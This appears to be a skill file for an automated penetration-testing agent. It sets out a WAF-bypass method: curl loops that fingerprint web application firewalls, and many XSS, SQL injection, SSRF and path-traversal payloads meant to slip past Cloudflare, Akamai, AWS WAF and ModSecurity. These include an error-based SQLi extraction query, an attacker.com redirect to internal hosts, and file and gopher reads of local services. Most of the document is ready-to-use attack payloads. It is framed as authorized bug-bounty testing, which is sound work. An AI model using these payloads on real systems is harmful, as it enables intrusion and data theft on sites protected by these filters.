# WAF Bypass — Cross-Cutting Filter Evasion

## Recording Proxy
ALL attack traffic MUST go through the recording MITM proxy. Set the proxy for every curl/HTTP
tool call: `export http_proxy=http://127.0.0.1:8788 https_proxy=http://127.0.0.1:8788`
and add `--cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem` to curl commands.

## HexBrain Intelligence
Before crafting bypasses, query HexBrain for known WAF-specific payloads:
```
GET https://hexbrainai.com/api/v1/payloads?category=waf-bypass&limit=20
Authorization: Bearer <hexbrain_api_key>
```
Also query the reports endpoint for WAF bypass disclosure patterns:
```
GET https://hexbrainai.com/api/v1/reports/search?query=waf+bypass&limit=10
```
HexBrain calls go DIRECT (no recording proxy) — they are intelligence lookups, not attack traffic.

---

## Purpose

WAF bypass is not a vulnerability class — it is a cross-cutting technique that amplifies every
injection finding. If you have a confirmed injection point (XSS, SQLi, SSTI, command injection,
SSRF) but the payload is blocked by a WAF/filter, this skill provides systematic bypass
methodology. Use it as a **chain skill** after any hunt-* skill confirms an injection point but
cannot land a payload.

## When to Use

Trigger when:
- An injection point is confirmed (parameter reflects/executes input) but the payload gets a
  403/406/block page, stripped output, or empty reflection.
- Response headers indicate a WAF: `Server: cloudflare`, `X-CDN: Akamai`, `X-Sucuri-ID`,
  `Server: AkamaiGHost`, `X-Powered-By: ASP.NET` with custom error pages, `Via:` headers
  showing proxy layers.
- A simple test (`<h2>test</h2>`) reflects but `<script>` does not.
- Error messages mention "security rule", "request blocked", "malicious request detected".

## Phase 1 — WAF Fingerprinting

Identify what you're fighting before attempting bypass.

```bash
# Probe response to known-blocked patterns
curl -s -o /dev/null -w "%{http_code}" "$TARGET/?test=<script>alert(1)</script>"
curl -s -o /dev/null -w "%{http_code}" "$TARGET/?test=SELECT%201"
curl -s -o /dev/null -w "%{http_code}" "$TARGET/?test=../../etc/passwd"
curl -s -o /dev/null -w "%{http_code}" "$TARGET/?test=normal_value"

# Check response headers for WAF signatures
curl -sI "$TARGET" | grep -iE "server:|x-cdn:|x-powered|via:|x-sucuri|x-akamai|cf-ray|x-fw-"

# WafW00f fingerprinting (if available)
wafw00f "$TARGET" 2>/dev/null
```

**Common WAF signatures:**
| Header/Behavior | WAF |
|---|---|
| `cf-ray:`, `Server: cloudflare` | Cloudflare |
| `Server: AkamaiGHost`, `X-Akamai-*` | Akamai |
| `X-Sucuri-ID`, `X-Sucuri-Cache` | Sucuri |
| `X-CDN: Imperva`, `X-Iinfo:` | Imperva/Incapsula |
| `Server: awselb/2.0`, `x-amzn-RequestId` | AWS WAF/ALB |
| `X-Powered-By: ASP.NET`, custom 403 | ModSecurity / IIS native |
| `Server: openresty` | OpenResty + lua-resty-waf |
| `X-Protected-By: Sqreen` | Sqreen |

## Phase 2 — Filter Logic Reverse Engineering

Determine WHAT is blocked (keyword, pattern, or context) before WHAT bypasses it.

### Step 1: Isolate the trigger
```bash
# Test individual characters/keywords in isolation
for char in "<" ">" "'" '"' "(" ")" "/" ";" "=" "{" "}"; do
  CODE=$(curl -s -o /dev/null -w "%{http_code}" "$TARGET/?q=$(python3 -c "import urllib.parse; print(urllib.parse.quote('${char}'))")")
  echo "$char → $CODE"
done

# Test keywords
for kw in "script" "alert" "onerror" "onclick" "SELECT" "UNION" "sleep" "eval" "javascript"; do
  CODE=$(curl -s -o /dev/null -w "%{http_code}" "$TARGET/?q=$kw")
  echo "$kw → $CODE"
done
```

### Step 2: Determine filter type
- **Blocklist (keyword):** `<script>` blocked, `<scrscriptipt>` passes → keyword strip
- **Blocklist (regex):** `<script>` blocked, `<ScRiPt>` blocked, `<script/x>` passes → regex without /i or incomplete
- **Allowlist:** Only alphanumeric passes → much harder, test encoding bypass
- **Context-aware:** `<script>` blocked in parameter but not in POST body or header → inconsistent enforcement
- **Length-based:** Short payloads pass, longer ones blocked → truncation/buffer bypass

### Step 3: Map the boundary
```bash
# Find the exact blocking threshold
# If <script> is blocked, test progressive construction
for payload in "<" "<s" "<sc" "<scr" "<scri" "<scrip" "<script" "<script>"; do
  ENC=$(python3 -c "import urllib.parse; print(urllib.parse.quote('$payload'))")
  CODE=$(curl -s -o /dev/null -w "%{http_code}" "$TARGET/?q=$ENC")
  echo "$payload → $CODE"
done
```

## Phase 3 — Encoding Bypass Techniques

### 3A: URL Encoding Chains
```
# Single encoding (most WAFs decode this)
%3Cscript%3E → <script>

# Double encoding (WAF decodes once, app decodes twice)
%253Cscript%253E → %3Cscript%3E → <script>

# Triple encoding (rare but works on multi-layer proxies)
%25253Cscript%25253E

# Mixed encoding
%3Cscr%69pt%3E  (partial encoding)
<scr%00ipt>     (null byte injection)

# Unicode encoding
%u003Cscript%u003E
<script> (JSON context)
```

### 3B: HTML Entity Encoding
```html
&#60;script&#62;        <!-- decimal entities -->
&#x3C;script&#x3E;      <!-- hex entities -->
&#0000060;script&#62;    <!-- padded decimal (WAF may not parse) -->
&lt;script&gt;           <!-- named entities (rarely bypass, but test) -->
&#x0003C;script&#x003E;  <!-- padded hex -->
```

### 3C: Null Byte / Whitespace Injection
```
<%00script>alert(1)</script>
<scri%00pt>alert(1)</script>
<script%20>alert(1)</script>
<script%09>alert(1)</script>    <!-- tab -->
<script%0a>alert(1)</script>    <!-- newline -->
<script%0d>alert(1)</script>    <!-- carriage return -->
<script%0d%0a>alert(1)</script> <!-- CRLF -->
<script/x>alert(1)</script>     <!-- forward slash attribute separator -->
```

### 3D: Case Variation and Tag Mutation
```html
<ScRiPt>alert(1)</sCrIpT>
<SCRIPT>alert(1)</SCRIPT>
<scRipt>alert(1)</scRipt>
<img SRC=x OnErRoR=alert(1)>
<svg/onload=alert(1)>
<svg onload=alert(1)//
<body/onload=alert(1)>
```

## Phase 4 — Context-Specific Bypass Payloads

### 4A: XSS WAF Bypass
```html
<!-- Tag alternatives (when <script> is blocked) -->
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<svg/onload=alert(1)>
<body onload=alert(1)>
<input onfocus=alert(1) autofocus>
<marquee onstart=alert(1)>
<details open ontoggle=alert(1)>
<video src=x onerror=alert(1)>
<audio src=x onerror=alert(1)>
<object data="javascript:alert(1)">
<iframe src="javascript:alert(1)">
<math><mtext><table><mglyph><svg><mtext><textarea><path id="</textarea><img onerror=alert(1) src=1>">

<!-- Event handler alternatives (when onerror is blocked) -->
<img src=x onload=alert(1)>     <!-- (needs valid src actually) -->
<svg/onload=alert(1)>
<body/onpageshow=alert(1)>
<input/onfocus=alert(1)/autofocus>
<details/open/ontoggle=alert(1)>
<embed/src=//14.rs>

<!-- Function alternatives (when alert is blocked) -->
<script>confirm(1)</script>
<script>prompt(1)</script>
<script>print()</script>
<script>window['al'+'ert'](1)</script>
<script>self['al'+'ert'](1)</script>
<script>this['al'+'ert'](1)</script>
<script>top[/al/.source+/ert/.source](1)</script>
<script>[].find(alert)</script>
<script>eval(atob('YWxlcnQoMSk='))</script>
<script>setTimeout('alert(1)')</script>
<script>Function('alert(1)')()</script>

<!-- Parentheses bypass (when () is blocked) -->
<script>alert`1`</script>
<script>onerror=alert;throw 1</script>
<img src=x onerror="window.onerror=alert;throw+1">
<script>location='javascript:alert%281%29'</script>
<script>{onerror=alert}throw 1</script>
<svg onload="window.onerror=alert;throw+document.domain">

<!-- javascript: protocol bypass -->
<a href="&#x6A;avascript:alert(1)">click</a>
<a href="jav&#x09;ascript:alert(1)">click</a>
<a href="jav%0aascript:alert(1)">click</a>
<a href="\x6Aavascript:alert(1)">click</a>
```

### 4B: SQLi WAF Bypass
```sql
-- Comment-based bypass
SELECT/**/1
UNI/**/ON SEL/**/ECT
UN%69ON SEL%45CT
/*!50000UNION*/+/*!50000SELECT*/

-- Case and whitespace
SeLeCt 1
select%091%09from
select(1)from
select`1`from

-- Alternative to spaces
UNION%0aSELECT
UNION%0bSELECT
UNION%0cSELECT
UNION%0dSELECT
UNION%a0SELECT

-- String concatenation bypass (when keywords blocked)
CONCAT(0x73656C656374) -- hex for 'select'
'+(SELECT+1)+' -- inline subquery
' or 1=1-- -  -- comment variation

-- Time-based alternatives
BENCHMARK(10000000,SHA1('test'))
pg_sleep(15)       -- PostgreSQL
WAITFOR DELAY '0:0:15'  -- MSSQL
SLEEP(15)          -- MySQL

-- Encoding
' %6Fr 1=1-- -   (hex-encoded 'or')
%27%20or%201%3D1--+-
```

### 4C: SSRF WAF Bypass
```
# When localhost/127.0.0.1 is blocked
http://0177.0.0.1/          (octal)
http://2130706433/           (decimal)
http://0x7f000001/           (hex)
http://127.1/                (short form)
http://[::1]/                (IPv6 loopback)
http://0/                    (zero)
http://127.0.0.1.nip.io/    (DNS rebinding service)
http://localtest.me/         (resolves to 127.0.0.1)
http://spoofed.burpcollaborator.net/ (redirect to internal)

# When http:// scheme is blocked
gopher://127.0.0.1:25/      (if gopher supported)
dict://127.0.0.1:6379/      (Redis interaction)
file:///etc/passwd           (local file read)

# Double redirect bypass
http://attacker.com/redirect → http://127.0.0.1/admin
```

### 4D: Path Traversal WAF Bypass
```
# When ../ is blocked
..%2f
..%252f
%2e%2e/
%2e%2e%2f
..%c0%af       (overlong UTF-8)
..%ef%bc%8f    (fullwidth solidus)
..\/
....//
..;/           (Tomcat path parameter)
```

## Phase 5 — Request-Level Evasion

### Content-Type Switching
```bash
# WAF may only inspect application/x-www-form-urlencoded but not JSON
curl -X POST "$TARGET/api" -H "Content-Type: application/json" -d '{"q":"<script>alert(1)</script>"}'

# Or multipart
curl -X POST "$TARGET/api" -F "q=<script>alert(1)</script>"

# Or XML
curl -X POST "$TARGET/api" -H "Content-Type: text/xml" -d '<q>&lt;script&gt;alert(1)&lt;/script&gt;</q>'
```

### HTTP Method Switching
```bash
# WAF may only filter GET parameters
curl -X POST "$TARGET/?safe=1" -d "q=<script>alert(1)</script>"
curl -X PUT "$TARGET/resource" -d "q=<script>alert(1)</script>"
```

### Chunked Transfer Encoding
```
Transfer-Encoding: chunked

5
<scri
3
pt>
9
alert(1)
a
</script>
0
```

### Header-Based Bypass
```bash
# Some WAFs trust requests from certain IPs/headers
curl -H "X-Originating-IP: 127.0.0.1" "$TARGET/?q=<script>alert(1)</script>"
curl -H "X-Forwarded-For: 127.0.0.1" "$TARGET/?q=<script>alert(1)</script>"
curl -H "X-Remote-IP: 127.0.0.1" "$TARGET/?q=<script>alert(1)</script>"
curl -H "X-Remote-Addr: 127.0.0.1" "$TARGET/?q=<script>alert(1)</script>"
curl -H "X-Custom-IP-Authorization: 127.0.0.1" "$TARGET/?q=<script>alert(1)</script>"

# Content-Length mismatch (some WAFs only inspect up to N bytes)
# Pad the beginning of the body with harmless data
python3 -c "print('a'*8000 + '<script>alert(1)</script>')" | curl -X POST -d @- "$TARGET/endpoint"
```

### HTTP/2 and Protocol-Level
```bash
# HTTP/2 may bypass WAFs that only inspect HTTP/1.1
curl --http2 "$TARGET/?q=<script>alert(1)</script>"

# HTTP/0.9 (extremely rare but some legacy WAFs)
# Request smuggling to bypass WAF (see hunt-http-smuggling)
```

## Phase 6 — Vendor-Specific Bypasses

### Cloudflare
```html
<svg onload=alert(1)//
<a"/onclick=(confirm)()>click
<svg/x=">"/onload=confirm()//
<details/open/ontoggle=confirm()>
<img ignored=() border=0 onerror=alert(1)>
```

### Akamai
```html
<d3v/onauxclick=[2].some(confirm)>click       <!-- Akamai Kona bypass -->
<details/open/ontoggle=confirm()>
<svg/onload=eval(atob('YWxlcnQoZG9jdW1lbnQuZG9tYWluKQ=='))>
```

### AWS WAF
```html
<img src=x onerror="a]]>lert(1)">
<svg/onload=self[`al`+`ert`](1)>
```

### Imperva/Incapsula
```html
<svg onload=alert(1)//
<img/src=x onerror=confirm(1)>
```

### ModSecurity (CRS)
```
Paranoia Level 1-2 bypasses:
<details/open/ontoggle=confirm()>
<svg/onload=eval(atob('YWxlcnQoMSk='))>

SQLi:
-1' and 1=(select 1 from(select count(*),concat((select(select concat(user(),0x7e)) from information_schema.tables limit 0,1),floor(rand(0)*2))x from information_schema.tables group by x)a)-- -
```

## Phase 7 — Validation Discipline

### Confirm bypass works (not false positive)
```bash
# Step 1: Confirm the injection point works (clean/unfiltered test)
curl -s "$TARGET/?q=<h2>UNIQUE_STRING_12345</h2>" | grep -c "UNIQUE_STRING_12345"

# Step 2: Confirm the WAF blocks the original payload
curl -s -o /dev/null -w "%{http_code}" "$TARGET/?q=<script>alert(1)</script>"
# Expected: 403 or stripped output

# Step 3: Confirm the bypass payload passes the WAF AND executes
curl -s "$TARGET/?q=BYPASS_PAYLOAD_HERE" | grep -c "BYPASS_MARKER"
# Must see the payload reflected/executed, not just a 200 status
```

### Evidence requirements
- Screenshot of blocked original payload (403 or stripped)
- Screenshot of bypass payload passing through AND executing
- WAF fingerprint evidence (response headers)
- Both through the recording proxy for L3 evidence

## Severity Classification

| Finding | Severity |
|---|---|
| WAF bypass enabling stored XSS on critical endpoint | Critical (chain) |
| WAF bypass enabling SQLi data extraction | Critical (chain) |
| WAF bypass enabling RCE via SSTI/command injection | Critical (chain) |
| WAF bypass enabling reflected XSS | High (chain) |
| WAF bypass enabling SSRF to cloud metadata | High (chain) |
| WAF bypass documented but no exploitable injection point | Informational |

**Note:** WAF bypass alone is never a standalone finding. It must be chained with an injection
vulnerability to have impact. The severity inherits from the injection class it enables.

## References

- Zseano's Methodology — WAF Bypass section (Akamai bypass, encoding chains, filter fingerprinting)
- PortSwigger Web Security Academy — WAF Bypass techniques
- OWASP WAF Bypass Cheat Sheet
- HackerOne reports: Cloudflare bypass chains, Akamai Kona bypasses
- PayloadsAllTheThings — WAF Bypass section
- Null byte injection techniques (<%00script>, etc.)

## Handoff

After confirming a WAF bypass:
- Chain to the underlying injection skill (`xss`, `sql-injection`, `ssrf`, `ssti`, etc.)
  with the working bypass payload as the starting point.
- Run `triage-validation` on the combined finding (injection + WAF bypass = real impact).
- Evidence must include BOTH the blocked original AND the successful bypass through recording proxy.
